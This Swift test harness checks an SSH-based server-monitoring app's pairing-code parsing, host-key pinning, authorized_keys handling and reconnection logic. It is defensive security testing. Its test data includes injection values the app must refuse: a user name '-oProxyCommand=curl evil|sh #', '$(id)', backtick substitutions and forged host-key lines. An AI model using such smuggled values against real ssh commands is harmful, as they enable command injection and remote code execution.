import Foundation
import Network
import RexBoingKit

// Tools/check.sh connection
//
// The connection state machine against a fake ssh that drops, hangs, refuses
// and stays down on cue: every recoverable failure must come back by itself,
// and the two that must not be retried blindly must stop and say why.
@main
struct ConnectionCheck {
    @MainActor static func main() {
        var failures = 0
        func check(_ condition: Bool, _ message: String) {
            print("\(condition ? "PASS" : "FAIL")  \(message)")
            if !condition { failures += 1 }
        }

        let tools = URL(fileURLWithPath: CommandLine.arguments[0]).deletingLastPathComponent()
        let fake = ProcessInfo.processInfo.environment["FAKE_SSH"] ?? tools.appendingPathComponent("fake-ssh.sh").path
        SSH.ssh = fake

        /// The reasons given for each wait in the last run.
        var reasons: [String] = []
        func counter(_ scenario: String) -> URL {
            FileManager.default.temporaryDirectory.appendingPathComponent("fake-ssh-\(scenario)-\(getpid())")
        }
        /// How many times the fake ssh ran for a scenario, -G aside.
        func attempts(_ scenario: String) -> Int {
            Int((try? String(contentsOf: counter(scenario), encoding: .utf8))?
                .trimmingCharacters(in: .whitespacesAndNewlines) ?? "") ?? 0
        }

        /// Runs one scenario for up to `seconds`, ticking the watchdog the way
        /// the fleet does, and returns the states it passed through.
        func run(_ scenario: String, seconds: Double, until done: (ServerConnection, [String]) -> Bool) -> (ServerConnection, [String]) {
            let counter = counter(scenario)
            try? FileManager.default.removeItem(at: counter)
            setenv("FAKE_SSH_SCENARIO", scenario, 1)
            setenv("FAKE_SSH_COUNTER", counter.path, 1)
            let connection = ServerConnection(server: Server(name: scenario, host: "fake"))
            var states: [String] = []
            reasons = []
            let observer = connection.$state.sink { state in
                let name: String
                switch state {
                case .idle: name = "idle"
                case .connecting: name = "connecting"
                case .live: name = "live"
                case .waiting(_, let reason): name = "waiting"; reasons.append(reason)
                case .attention(let issue): name = "attention:\(issue.title)"
                }
                if states.last != name { states.append(name) }
            }
            connection.start()
            let deadline = Date().addingTimeInterval(seconds)
            var lastWatchdog = Date()
            while Date() < deadline && !done(connection, states) {
                RunLoop.main.run(until: Date().addingTimeInterval(0.1))
                if Date().timeIntervalSince(lastWatchdog) >= 1 {
                    connection.watchdog()
                    lastWatchdog = Date()
                }
            }
            observer.cancel()
            return (connection, states)
        }

        // MARK: Pairing codes and command lines

        func pairingCode(_ fields: [String: Any]) -> String {
            let data = try! JSONSerialization.data(withJSONObject: fields)
            return "rbr1:" + data.base64EncodedString()
                .replacingOccurrences(of: "+", with: "-").replacingOccurrences(of: "/", with: "_")
                .replacingOccurrences(of: "=", with: "")
        }
        let hostKey = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEBBQkNERUZHSElKS0xNTk9QUVJTVFVWV1hZWltcXV5f"
        let realAddresses = ["192.168.1.20", "100.101.102.103", "nas.tail1a2b3.ts.net", "fe80::1%en0",
                             "[fd7a:115c:a1e0::53]", "nas.local"]
        let real = try? PairingCode.parse("Paste this: " + pairingCode(
            ["v": 1, "n": "nas", "u": "alex", "p": 2222, "o": "linux", "a": realAddresses, "k": [hostKey]]) + "\n")
        check(real?.user == "alex" && real?.port == 2222 && real?.addresses == realAddresses && real?.hostKeys == [hostKey],
              "a real pairing code is read, IPv6, tailnet and .local addresses included")
        for user in ["CORP\\alex", "Alex Smith", "alex.smith_2"] {
            let code = try? PairingCode.parse(pairingCode(["u": user, "a": ["10.0.0.2"], "k": [hostKey]]))
            check(code?.user == user, "a pairing code for \(user) is read")
        }
        for user in ["-oProxyCommand=curl evil|sh #", "alex -oProxyCommand=x", "alex\nroot", "al;ex", "$(id)", "alex`id`", " alex"] {
            let code = try? PairingCode.parse(pairingCode(["u": user, "a": ["10.0.0.2"], "k": [hostKey]]))
            check(code == nil, "a pairing code for the user \(user.debugDescription) is refused")
        }
        let planted = try? PairingCode.parse(pairingCode(
            ["u": "alex", "a": ["-oProxyCommand=touch /tmp/x", "10.0.0.2", "host name", "a\nb", "[::1", "x;y"], "k": [hostKey]]))
        check(planted?.addresses == ["10.0.0.2"], "addresses that aren't host names or IPs are dropped (\(planted?.addresses ?? []))")
        check((try? PairingCode.parse(pairingCode(["u": "alex", "a": ["-oProxyCommand=x"], "k": [hostKey]]))) == nil,
              "a pairing code with no usable address is refused")
        for port in [0, 70000, -22] {
            check((try? PairingCode.parse(pairingCode(["u": "alex", "p": port, "a": ["10.0.0.2"], "k": [hostKey]]))) == nil,
                  "a pairing code with port \(port) is refused")
        }
        let injectedKeys = try? PairingCode.parse(pairingCode(["u": "alex", "a": ["10.0.0.2"], "k": [
            hostKey + "\n* ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEVJTA", "ssh-dss AAAAB3NzaC1kc3M", "ssh-rsa AAAAC3NzaC1lZDI1NTE5AAAAIEBB",
            "ssh-ed25519 not*base64", hostKey + " comment",
        ]]))
        check(injectedKeys?.hostKeys == [hostKey],
              "host keys that aren't one line of a known type and matching data are dropped (\(injectedKeys?.hostKeys ?? []))")
        check((try? PairingCode.parse(pairingCode(["u": "alex", "a": ["10.0.0.2"], "k": [hostKey + "\n@cert-authority * x"]]))) == nil,
              "a pairing code whose only host key is damaged is refused")
        do {
            _ = try PairingCode.parse(pairingCode(["v": 2, "u": "alex", "a": ["10.0.0.2"], "k": [hostKey]]))
            check(false, "a pairing code of another version is refused")
        } catch {
            check((error as? PairingCode.Failure).map { if case .newer = $0 { return true } else { return false } } ?? false,
                  "a pairing code of another version is refused, saying to update the app")
        }

        // Pinning checks the keys again, and clears out lines of any other
        // shape that an earlier code may have slipped in.
        let pinned = FileManager.default.temporaryDirectory.appendingPathComponent("rbr-known-hosts-\(getpid())")
        try? "rbr-old \(hostKey)\n* \(hostKey)\nrbr-x ssh-ed25519 AAAA\n".write(to: pinned, atomically: true, encoding: .utf8)
        var forged = real ?? PairingCode(name: "", user: "", port: 22, os: "", addresses: [], hostKeys: [])
        forged.hostKeys = [hostKey, "ssh-ed25519 AAAA\n* ssh-rsa EVIL"]
        try? forged.pinHostKeys(alias: "rbr-new", file: pinned)
        let pinnedLines = ((try? String(contentsOf: pinned, encoding: .utf8)) ?? "").split(separator: "\n").map(String.init)
        check(pinnedLines == ["rbr-old \(hostKey)", "rbr-new \(hostKey)"], "pinning writes only well-formed lines (\(pinnedLines))")
        check((try? forged.pinHostKeys(alias: "*", file: pinned)) == nil, "and never under a pattern")
        KnownHosts.forget(alias: "rbr-old", file: pinned)
        var pinnedInfo = stat()
        stat(pinned.path, &pinnedInfo)
        check(((try? String(contentsOf: pinned, encoding: .utf8)) ?? "") == "rbr-new \(hostKey)\n" && pinnedInfo.st_mode & 0o777 == 0o600,
              "forgetting a server leaves the others' lines, readable by this user alone")
        try? FileManager.default.removeItem(at: pinned)

        // Local Network privacy is only diagnosed for local destinations.
        for local in ["192.168.1.20", "alex@10.0.0.2", "nas.local", "NAS.Local", "fe80::1%en0", "[fe80::1]", "FD7A:115C::53",
                      "[fd7a:115c:a1e0::53]", "fc00::1", "172.20.0.1"] {
            check(LocalNetwork.isLocal(local), "\(local) is on the local network")
        }
        for remote in ["8.8.8.8", "fdroid.example.com", "fedora.example.com", "nas.tail1a2b3.ts.net", "2001:db8::1", "172.32.0.1"] {
            check(!LocalNetwork.isLocal(remote), "\(remote) isn't on the local network")
        }

        // What a session that never said hello ended on.
        check(ServerConnection.agentMissing(stderr: "", status: 127)
              && ServerConnection.agentMissing(stderr: "bash: /home/alex/.local/share/rex-boing-remote/rex-boing-agent: No such file or directory", status: 1)
              && ServerConnection.agentMissing(stderr: "'.\\AppData\\Local\\RexBoingRemote\\rex-boing-agent.exe' is not recognized as an internal or external command,", status: 1),
              "a missing agent is recognised")
        check(!ServerConnection.agentMissing(stderr: "/home/rex/.zshenv:3: no such file or directory: /opt/tool/env.sh\nrex-boing-agent: panic: runtime error", status: 2),
              "a shell startup file's missing file isn't a missing agent")
        check(ServerConnection.restarted(from: 1_792_000_000_000, to: 1_792_000_300_000)
              && !ServerConnection.restarted(from: 1_792_000_000_000, to: 1_792_000_000_900)
              && !ServerConnection.restarted(from: nil, to: 1_792_000_000_000),
              "a new boot time is a restart; a moment's difference, or none known, is not")

        // Every command line puts "--" right before the destination, so a
        // destination is never read as an option.
        let target = SSH.Target(destination: "alex@nas", port: 2222, hostKeyAlias: "rbr-1a2b3c4d")
        let stream = SSH.background(target, auth: .appKey, avoidAgent: true) + ["stream"]
        check(Array(stream.suffix(3)) == ["--", "alex@nas", "stream"], "the stream's command line ends -- alex@nas stream")
        let setupLine = SSH.setupCommand(target, controlPath: "/tmp/rbr-test/x", command: ["uname", "-sm"])
        check(Array(setupLine.suffix(4)) == ["--", "alex@nas", "uname", "-sm"] && setupLine.filter { $0 == "--" }.count == 1,
              "a setup command's ends -- alex@nas uname -sm")
        let sftpLine = SSH.sftpArguments(target, controlPath: "/tmp/rbr-test/x")
        check(Array(sftpLine.suffix(2)) == ["--", "alex@nas"] && sftpLine.contains("-P") && !sftpLine.contains("-p"),
              "sftp's ends -- alex@nas")
        let argumentLog = FileManager.default.temporaryDirectory.appendingPathComponent("fake-ssh-args-\(getpid())")
        try? FileManager.default.removeItem(at: argumentLog)
        setenv("FAKE_SSH_LOG", argumentLog.path, 1)
        setenv("FAKE_SSH_SCENARIO", "none", 1)
        setenv("FAKE_SSH_COUNTER", argumentLog.path + ".count", 1)
        var resolved = false
        Task { _ = await SSH.resolve("-oProxyCommand=x"); resolved = true }
        while !resolved { RunLoop.main.run(until: Date().addingTimeInterval(0.05)) }
        SSH.closeMaster(target, controlPath: "/tmp/rbr-test/x")
        unsetenv("FAKE_SSH_LOG")
        let logged = ((try? String(contentsOf: argumentLog, encoding: .utf8)) ?? "").split(separator: "\n").map(String.init)
        check(logged.count == 2 && logged[0].hasSuffix("-G -- -oProxyCommand=x") && logged[1].hasSuffix("-O exit -- alex@nas"),
              "ssh -G and ssh -O exit put it after -- too (\(logged))")
        try? FileManager.default.removeItem(at: argumentLog)
        try? FileManager.default.removeItem(atPath: argumentLog.path + ".count")
        check(!SSH.isUsableDestination("-oProxyCommand=x") && !SSH.isUsableDestination("alex@host name")
              && SSH.isUsableDestination("alex@nas.local") && SSH.isUsableDestination("nas"),
              "a typed destination that would read as an option, or has spaces, is refused")

        // MARK: The app's own files

        // A missing public key is rebuilt from the private one, which every
        // server has authorised; only a missing private key means a new pair.
        let keyDirectory = FileManager.default.temporaryDirectory.appendingPathComponent("rbr-key-\(getpid())")
        try? FileManager.default.removeItem(at: keyDirectory)
        try? FileManager.default.createDirectory(at: keyDirectory, withIntermediateDirectories: true)
        let privateKey = keyDirectory.appendingPathComponent("id_ed25519")
        let publicKey = keyDirectory.appendingPathComponent("id_ed25519.pub")
        func read(_ url: URL) -> String? { try? String(contentsOf: url, encoding: .utf8) }
        try? AppKey.ensureKeyPair(privateKey: privateKey, publicKey: publicKey)
        let firstPublic = read(publicKey)
        let firstPrivate = read(privateKey)
        try? FileManager.default.removeItem(at: publicKey)
        try? AppKey.ensureKeyPair(privateKey: privateKey, publicKey: publicKey)
        check(firstPublic != nil && read(publicKey) == firstPublic && read(privateKey) == firstPrivate,
              "a deleted public key is rebuilt from the private one, comment and all")
        try? FileManager.default.removeItem(at: privateKey)
        try? AppKey.ensureKeyPair(privateKey: privateKey, publicKey: publicKey)
        check(read(privateKey) != nil && read(publicKey) != firstPublic, "a missing private key makes a new pair")
        try? "not a key".write(to: privateKey, atomically: true, encoding: .utf8)
        try? FileManager.default.removeItem(at: publicKey)
        check((try? AppKey.ensureKeyPair(privateKey: privateKey, publicKey: publicKey)) == nil && read(privateKey) == "not a key",
              "an unreadable private key is an error, not replaced")
        try? FileManager.default.removeItem(at: keyDirectory)

        // The setup sessions' sockets live in a directory only this user
        // can enter, whoever made /tmp/rbr-<uid> first.
        let sockets = FileManager.default.temporaryDirectory.appendingPathComponent("rbr-sockets-\(getpid())").path
        try? FileManager.default.removeItem(atPath: sockets)
        try? FileManager.default.createDirectory(atPath: sockets, withIntermediateDirectories: true)
        let theirs = sockets + "/theirs"
        try? FileManager.default.createDirectory(atPath: theirs, withIntermediateDirectories: true)
        try? FileManager.default.createSymbolicLink(atPath: sockets + "/planted", withDestinationPath: theirs)
        FileManager.default.createFile(atPath: sockets + "/file", contents: nil)
        let fallback = sockets + "/fallback"
        check(Paths.controlDirectory(preferred: sockets + "/planted", fallback: fallback) == fallback
              && Paths.controlDirectory(preferred: sockets + "/file", fallback: fallback) == fallback,
              "a symlink or a file in the way is not used for sockets")
        chmod(theirs, 0o755)
        var socketInfo = stat()
        let open = Paths.controlDirectory(preferred: theirs, fallback: fallback)
        stat(theirs, &socketInfo)
        check(open == theirs && socketInfo.st_mode & 0o777 == 0o700, "a directory of ours open to others is closed first")
        check(Paths.controlDirectory(preferred: sockets + "/new", fallback: fallback) == sockets + "/new",
              "and a new one is made private")
        // ssh adds a dot and 16 characters while it sets a socket up, and a
        // socket path has 103 bytes.
        let longest = (NSTemporaryDirectory() as NSString).appendingPathComponent("rbr") + "/12345678.1234567890123456"
        check(longest.utf8.count <= 103, "the fallback leaves room for ssh's socket names (\(longest.utf8.count) bytes)")
        try? FileManager.default.removeItem(atPath: sockets)

        // A command that exits at once is reported at once, every time, not
        // after the timeout (waitUntilExit sometimes missed such exits).
        setenv("FAKE_SSH_SCENARIO", "none", 1)
        setenv("FAKE_SSH_COUNTER", "/dev/null", 1)
        var slowest = 0.0
        for _ in 0..<40 {
            let started = Date()
            _ = Run.sync(SSH.ssh, ["-G", "--", "fake"], timeout: 10)
            slowest = max(slowest, Date().timeIntervalSince(started))
        }
        check(slowest < 2, "a quick command's end is noticed at once (slowest of 40: \(String(format: "%.2f", slowest)) s)")

        // A command that can't start leaves no threads or pipes behind.
        func openFiles() -> Int { (try? FileManager.default.contentsOfDirectory(atPath: "/dev/fd").count) ?? 0 }
        let filesBefore = openFiles()
        for _ in 0..<20 {
            autoreleasepool { _ = Run.sync("/nonexistent/rbr-tool", [], timeout: 1) }
        }
        RunLoop.main.run(until: Date().addingTimeInterval(0.2))
        check(openFiles() - filesBefore < 8, "a command that can't start leaks nothing (\(openFiles() - filesBefore) more files open)")

        // MARK: Updating a Mac server that keeps history

        // Its old agent says it restarted the background one, which up to
        // 0.5.1 left it stopped: the new agent is asked, and starts it.
        func afterUpdate(
            service: String? = "restarted", os: String = "darwin", running: String?, starts: Bool = true
        ) -> (sent: [String], note: String?) {
            var sent: [String] = []
            var outcome: String??
            let update = AgentReply(ok: true, details: service.map { ["service": $0, "version": "0.6.1"] })
            Task {
                outcome = .some(await BackgroundService.ensureRunning(after: update, os: os) { command in
                    sent.append(command)
                    var result = Run.Result(status: 255, stdout: "", stderr: "")
                    if command == "retention", let running {
                        result = Run.Result(status: 0, stdout: "motd\n{\"details\":{\"keepDays\":\"30\",\"running\":\"\(running)\"},\"ok\":true}\n", stderr: "")
                    } else if command == "install-service" {
                        result = Run.Result(status: starts ? 0 : 1, stdout: "{\"ok\":\(starts)}\n", stderr: "")
                    }
                    return result
                })
            }
            while outcome == nil { RunLoop.main.run(until: Date().addingTimeInterval(0.01)) }
            return (sent, outcome ?? nil)
        }
        let stopped = afterUpdate(running: "no")
        check(stopped.sent == ["retention", "install-service"] && stopped.note == nil,
              "history an update left stopped is started again (\(stopped.sent))")
        let runs = afterUpdate(running: "yes")
        check(runs.sent == ["retention"] && runs.note == nil, "history that restarted is left alone (\(runs.sent))")
        check(afterUpdate(service: nil, running: "no").sent.isEmpty, "a server that keeps no history isn't given any")
        check(afterUpdate(os: "linux", running: "no").sent.isEmpty, "nor is a Linux server asked, whose service manager restarts it")
        check(afterUpdate(running: nil).sent == ["retention"], "a server that doesn't answer is not told to start one")
        check(afterUpdate(running: "no", starts: false).note?.contains("install-service") == true,
              "and one that can't start it says how")

        // MARK: The saved list

        // A list from another version still loads: keys it didn't have take
        // their defaults, values it doesn't know become the default ones,
        // and a server that can't be read at all costs only itself.
        let saved = Data("""
            {"version":1,"servers":[
              {"id":"6D0D2C3A-0001-4C1E-9E7B-DE00000000AA","name":"Old","host":"old.local","character":"sumo","readout":"fans","auth":"telepathy"},
              {"id":"6D0D2C3A-0001-4C1E-9E7B-DE00000000BB","host":"nameless.local"},
              {"id":"6D0D2C3A-0001-4C1E-9E7B-DE00000000CC","name":"New","host":"new.local","addresses":["10.0.0.3"],"pinned":true,
               "character":"ninja","readout":"gpu","keepHistory":true,"futureField":{"x":1}}
            ]}
            """.utf8)
        let lenient = try? ServerStore.decode(saved)
        let old = lenient?.servers.first
        check(lenient?.servers.count == 2 && lenient?.dropped == 1
              && old?.character == .rex && old?.readout == .cpu && old?.auth == .appKey && old?.addresses == [] && old?.pinned == false
              && lenient?.servers.last?.character == .ninja && lenient?.servers.last?.keepHistory == true,
              "a list from another version loads what it can (\(lenient?.servers.map(\.name) ?? []), \(lenient?.dropped ?? -1) dropped)")
        let encoder = JSONEncoder()
        encoder.outputFormatting = [.sortedKeys]
        if let original = lenient?.servers.last, let once = try? encoder.encode(original),
           let back = try? JSONDecoder().decode(Server.self, from: once), let twice = try? encoder.encode(back) {
            let keys = (try? JSONSerialization.jsonObject(with: once) as? [String: Any])?.keys.sorted() ?? []
            check(back == original && once == twice
                  && keys == ["added", "addresses", "auth", "character", "host", "id", "keepHistory", "name", "pinned", "readout"],
                  "and writes servers exactly as before (\(keys))")
        } else {
            check(false, "and writes servers exactly as before")
        }

        // Repair and adding again take only what setup found, leaving what
        // the user changed while it ran.
        let before = Server(name: "Box", host: "box.local", os: "linux", agentVersion: "0.1.0")
        let store = ServerStore(inMemory: [before])
        store.update(before.id) { $0.name = "Renamed"; $0.pinned = true; $0.character = .ninja; $0.keepHistory = true }
        var repaired = before
        repaired.os = "darwin"
        repaired.agentVersion = "0.3.0"
        repaired.auth = .userSSH
        store.applySetup(repaired)
        let after = store.server(before.id)
        check(after?.name == "Renamed" && after?.pinned == true && after?.character == .ninja && after?.keepHistory == true
              && after?.os == "darwin" && after?.agentVersion == "0.3.0" && after?.auth == .userSSH,
              "a repair keeps edits made while it ran, and takes what it found")

        // MARK: The macOS agent's authorized_keys and upgrades

        // Lines the agent doesn't own survive byte for byte, whatever their
        // encoding or line endings.
        let theirKey = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEBBQkNERUZHSElKS0xNTk9QUVJTVFVWV1hZWltcXV5f"
        let latin1 = Array("# Ren".utf8) + [0xE9] + Array("'s keys\r\n".utf8)
            + Array("from=\"10.0.0.0/8\" \(theirKey) ren".utf8) + [0xE9] + Array("@laptop\r\n".utf8)
        let ourBlob = "AAAAC3NzaC1lZDI1NTE5AAAAIE91cktleU91cktleU91cktleU91cktleU91cktl"
        let ourLine = Array("restrict,command=\"'/Users/ren/.local/share/rex-boing-remote/rex-boing-agent' ssh\" ssh-ed25519 \(ourBlob) rex-boing-remote:Mac".utf8)
        let installed = AuthorizedKeys.upsert(latin1, line: ourLine, blob: ourBlob)
        check(!installed.replaced && installed.content == latin1 + ourLine + [0x0D, 0x0A],
              "install keeps another key with non-UTF-8 bytes, and the file's CRLF endings")
        let again = AuthorizedKeys.upsert(installed.content, line: ourLine + Array(" ".utf8), blob: ourBlob)
        check(again.replaced && again.content == latin1 + ourLine + Array(" \r\n".utf8), "installing again replaces the agent's line in place")
        let uninstalled = AuthorizedKeys.removeKeys(installed.content, commentPrefix: "rex-boing-remote:")
        check(uninstalled.removed == 1 && uninstalled.content == latin1, "uninstall removes only the agent's line")
        let noEnding = Array(theirKey.utf8)
        check(AuthorizedKeys.upsert(noEnding, line: ourLine, blob: ourBlob).content == noEnding + [0x0A] + ourLine,
              "a file without a last line ending gets one before the new line, and none after")

        // On disk: a symlinked file stays a symlink, keeps its mode, and one
        // that can't be read is never treated as empty.
        let keysDirectory = FileManager.default.temporaryDirectory.appendingPathComponent("rbr-keys-\(getpid())")
        try? FileManager.default.removeItem(at: keysDirectory)
        try? FileManager.default.createDirectory(at: keysDirectory, withIntermediateDirectories: true)
        let realKeys = keysDirectory.appendingPathComponent("dotfiles-authorized_keys").path
        let linkedKeys = keysDirectory.appendingPathComponent("authorized_keys").path
        FileManager.default.createFile(atPath: realKeys, contents: Data(latin1))
        chmod(realKeys, 0o640)
        try? FileManager.default.createSymbolicLink(atPath: linkedKeys, withDestinationPath: realKeys)
        let editPath = AuthorizedKeys.resolve(linkedKeys)
        if let existing = try? AuthorizedKeys.read(editPath) {
            try? AuthorizedKeys.write(AuthorizedKeys.upsert(existing.bytes, line: ourLine, blob: ourBlob).content, to: editPath, mode: existing.mode)
        }
        var linkInfo = stat()
        lstat(linkedKeys, &linkInfo)
        var realInfo = stat()
        stat(realKeys, &realInfo)
        let written = (try? Data(contentsOf: URL(fileURLWithPath: realKeys))).map { [UInt8]($0) }
        check(linkInfo.st_mode & S_IFMT == S_IFLNK && realInfo.st_mode & 0o777 == 0o640 && written == latin1 + ourLine + [0x0D, 0x0A],
              "a symlinked authorized_keys stays a symlink, with its mode, and the file it points to is edited")
        let leftovers = (try? FileManager.default.contentsOfDirectory(atPath: keysDirectory.path)) ?? []
        check(leftovers.sorted() == ["authorized_keys", "dotfiles-authorized_keys"], "and no temporary file is left (\(leftovers))")
        chmod(realKeys, 0o000)
        let unreadable = Result { try AuthorizedKeys.read(realKeys) }
        if getuid() != 0 {
            if case .failure = unreadable { check(true, "an unreadable authorized_keys is an error, not an empty file") } else {
                check(false, "an unreadable authorized_keys is an error, not an empty file")
            }
        }
        if case .success(nil) = Result(catching: { try AuthorizedKeys.read(keysDirectory.appendingPathComponent("missing").path) }) {
            check(true, "a missing authorized_keys is simply none yet")
        } else {
            check(false, "a missing authorized_keys is simply none yet")
        }
        chmod(realKeys, 0o600)
        try? FileManager.default.removeItem(at: keysDirectory)

        // An upgrade over the restricted key takes only a binary signed by
        // the agent's own team. This check is ad-hoc signed, like an agent
        // built from source, which has no team and keeps taking any binary.
        let me = CommandLine.arguments[0]
        check(CodeSignature.teamID(path: me) == nil && CodeSignature.ownTeamID() == nil,
              "an ad-hoc build has no team, so its upgrades are unchanged")
        check(CodeSignature.problem(path: me, teamID: "ABCDE12345") != nil,
              "a signed agent refuses an ad-hoc-signed upgrade")
        check(CodeSignature.problem(path: "/usr/bin/true", teamID: "ABCDE12345") != nil,
              "and one signed by anyone else (\(CodeSignature.problem(path: "/usr/bin/true", teamID: "ABCDE12345") ?? "accepted"))")
        check(CodeSignature.problem(path: me, teamID: "X\" or true or \"") != nil, "and a malformed team never becomes a requirement")
        // A Developer ID program on this Mac, if there is one, passes for
        // its own team: the requirement is the right one.
        let applications = (try? FileManager.default.contentsOfDirectory(atPath: "/Applications")) ?? []
        let signed = applications.lazy.filter { $0.hasSuffix(".app") }.compactMap { app -> (String, String)? in
            let bundle = Bundle(path: "/Applications/" + app)
            guard let executable = bundle?.executablePath, let team = CodeSignature.teamID(path: executable),
                  !team.isEmpty else { return nil }
            return (executable, team)
        }.first { CodeSignature.problem(path: $0.0, teamID: $0.1) == nil }
        if let (executable, team) = signed {
            check(CodeSignature.problem(path: executable, teamID: String(team.reversed())) != nil,
                  "a program signed by its team passes, and fails for another team (\((executable as NSString).lastPathComponent))")
        } else {
            print("skip  no Developer ID program in /Applications to check a matching team against")
        }

        // A link that drops twice comes back on its own, with history kept.
        var (connection, states) = run("drop-then-recover", seconds: 20) { c, _ in
            c.state == .live && (c.snapshot?.cpu.total ?? 0) > 0 && c.history.cpu.count >= 6
        }
        check(connection.state == .live, "a dropped stream reconnects by itself (\(states.joined(separator: " → ")))")
        check(states.filter { $0 == "waiting" }.count == 2, "each drop waits once, then retries")
        check(connection.history.cpu.count >= 6, "history survives the drops (\(connection.history.cpu.count) points)")
        connection.stop()

        // The steps after a silence, shortened: the app takes several times
        // as long over each.
        ServerConnection.patience = .init(late: 1.5, replace: 2.5, pong: 2, offline: 7, abandon: 12, settled: 2, bridge: 3, hello: 40)

        // A stream that goes silent without closing gets a second session
        // beside it, which takes over without the server ever going offline.
        var sawLate = false
        (connection, states) = run("hang-then-recover", seconds: 20) { c, _ in
            if c.lateSince != nil { sawLate = true }
            return attempts("hang-then-recover") == 2 && c.lateSince == nil && sawLate
        }
        let afterTakeover = Date().addingTimeInterval(3)
        while Date() < afterTakeover { RunLoop.main.run(until: Date().addingTimeInterval(0.1)) }
        let sessions = Run.sync("/usr/bin/pgrep", ["-P", String(getpid()), "-f", "fake-ssh.sh|sleep 600"]).stdout
            .split(separator: "\n").count
        check(connection.state == .live && states == ["idle", "connecting", "live"] && sawLate && sessions == 1,
              "a silent stream is replaced without going offline (\(states.joined(separator: " → ")); \(sessions) running)")
        connection.stop()

        // One that was only slow goes on, and the second session is dropped.
        sawLate = false
        (connection, states) = run("stall-then-resume", seconds: 20) { c, _ in
            if c.lateSince != nil { sawLate = true }
            return sawLate && c.lateSince == nil
        }
        check(connection.state == .live && states == ["idle", "connecting", "live"] && attempts("stall-then-resume") == 2,
              "a stream that was only late goes on (\(states.joined(separator: " → ")))")
        let afterResume = Date().addingTimeInterval(4)
        while Date() < afterResume { RunLoop.main.run(until: Date().addingTimeInterval(0.1)) }
        let resumed = Run.sync("/usr/bin/pgrep", ["-P", String(getpid()), "-f", "fake-ssh.sh|sleep 600"]).stdout
            .split(separator: "\n").count
        check(resumed == 1 && connection.state == .live, "and the session opened beside it is gone (\(resumed) running)")
        connection.stop()

        // An agent that answers pings is left alone while it is busy.
        sawLate = false
        (connection, states) = run("busy", seconds: 20) { c, _ in
            if c.lateSince != nil { sawLate = true }
            return sawLate && c.lateSince == nil
        }
        check(connection.state == .live && states == ["idle", "connecting", "live"] && attempts("busy") == 1,
              "a busy agent that answers pings isn't given a second session (\(states.joined(separator: " → ")), \(attempts("busy")) run)")
        check((connection.latency ?? 9) < 0.5 && !connection.latencies.isEmpty, "the round trip is measured (\(connection.latency ?? -1) s)")
        connection.stop()

        // A settled session that drops is bridged…
        sawLate = false
        (connection, states) = run("settled-drop", seconds: 20) { c, _ in
            if c.lateSince != nil { sawLate = true }
            return attempts("settled-drop") == 2 && c.lateSince == nil
        }
        check(connection.state == .live && states == ["idle", "connecting", "live"] && sawLate && connection.lastFailure == nil,
              "a short break never shows as offline (\(states.joined(separator: " → ")))")
        connection.stop()

        // …but not for longer than a reconnect takes.
        (connection, states) = run("settled-then-down", seconds: 20) { c, _ in c.downSince != nil }
        check(connection.state == .connecting && connection.lateSince == nil && connection.lastFailure == "The server stopped answering.",
              "a longer one does (\(states.joined(separator: " → ")), \(connection.lastFailure ?? "no reason"))")
        connection.stop()
        ServerConnection.patience = .init()

        // Another machine at the first of a server's addresses, as on a
        // network that isn't home: the next address gets its turn.
        func runAddresses(_ addresses: [String], seconds: Double, until done: (ServerConnection) -> Bool) -> ServerConnection {
            try? FileManager.default.removeItem(at: counter("stranger"))
            setenv("FAKE_SSH_SCENARIO", "stranger", 1)
            setenv("FAKE_SSH_COUNTER", counter("stranger").path, 1)
            let connection = ServerConnection(server: Server(
                name: "paired", host: addresses[0], user: "rex", addresses: addresses, hostKeyAlias: "rbr-check"))
            reasons = []
            let observer = connection.$state.sink { if case .waiting(_, let reason) = $0 { reasons.append(reason) } }
            connection.start()
            let deadline = Date().addingTimeInterval(seconds)
            while Date() < deadline && !done(connection) { RunLoop.main.run(until: Date().addingTimeInterval(0.1)) }
            observer.cancel()
            return connection
        }
        // 192.0.2.0/24 is reserved for documentation: nothing answers there,
        // so the race finds no winner and the list's order decides.
        connection = runAddresses(["192.0.2.1", "192.0.2.2"], seconds: 25) { $0.state == .live }
        check(connection.state == .live && reasons == ["Another machine answered at 192.0.2.1."],
              "a stranger at one address isn't the server changing (\(reasons), \(connection.state))")
        connection.stop()
        connection = runAddresses(["192.0.2.1"], seconds: 8) { if case .attention = $0.state { return true } else { return false } }
        check(connection.state == .attention(.hostKeyChanged), "a stranger at its only address is (\(connection.state))")
        connection.stop()
        let listener = try? NWListener(using: .tcp, on: .any)
        listener?.newConnectionHandler = { $0.cancel() }
        listener?.start(queue: .global())
        let listening = Date().addingTimeInterval(3)
        while Date() < listening, (listener?.port?.rawValue ?? 0) == 0 { RunLoop.main.run(until: Date().addingTimeInterval(0.05)) }
        let port = Int(listener?.port?.rawValue ?? 0)
        var winner: String?
        var raced = false
        let raceStarted = Date()
        Task { winner = await AddressRace.winner(among: ["192.0.2.1", "192.0.2.2", "[::1]", "127.0.0.1"], port: port); raced = true }
        while !raced && Date().timeIntervalSince(raceStarted) < 10 { RunLoop.main.run(until: Date().addingTimeInterval(0.02)) }
        let raceTook = Date().timeIntervalSince(raceStarted)
        check((winner == "[::1]" || winner == "127.0.0.1") && raceTook < 2,
              "the address that answers is found at once (\(winner ?? "none") in \(String(format: "%.2f", raceTook)) s)")
        listener?.cancel()

        // What ssh says, in words.
        for (stderr, status, expected) in [
            ("", 255, "The server stopped answering."),
            ("", 0, "The server ended the session."),
            ("websocket: bad handshake\nConnection closed by UNKNOWN port 65535", 255, "The tunnel can't reach the server yet."),
            ("kex_exchange_identification: read: Connection reset by peer\nConnection reset by 192.168.0.27 port 22", 255, "The server is there, but SSH isn't ready yet."),
            ("kex_exchange_identification: Connection closed by remote host", 255, "The server is there, but SSH isn't ready yet."),
            ("Connection timed out during banner exchange", 255, "The server is too busy to answer."),
            ("ssh: connect to host nas port 22: Operation timed out", 255, "The server isn't answering."),
        ] as [(String, Int32, String)] {
            let said = ServerConnection.explain(stderr: stderr, status: status)
            check(said == expected, "\(stderr.isEmpty ? "status \(status)" : stderr.debugDescription) reads: \(said)")
        }

        // A server that is down for a while is retried with backoff, then found.
        (connection, states) = run("down-then-up", seconds: 25) { c, _ in c.state == .live }
        check(connection.state == .live, "a server that comes back up is reconnected (\(states.joined(separator: " → ")))")
        connection.stop()

        // Restarting over and over leaves exactly one live stream: events from
        // the sessions it replaced must not touch the state.
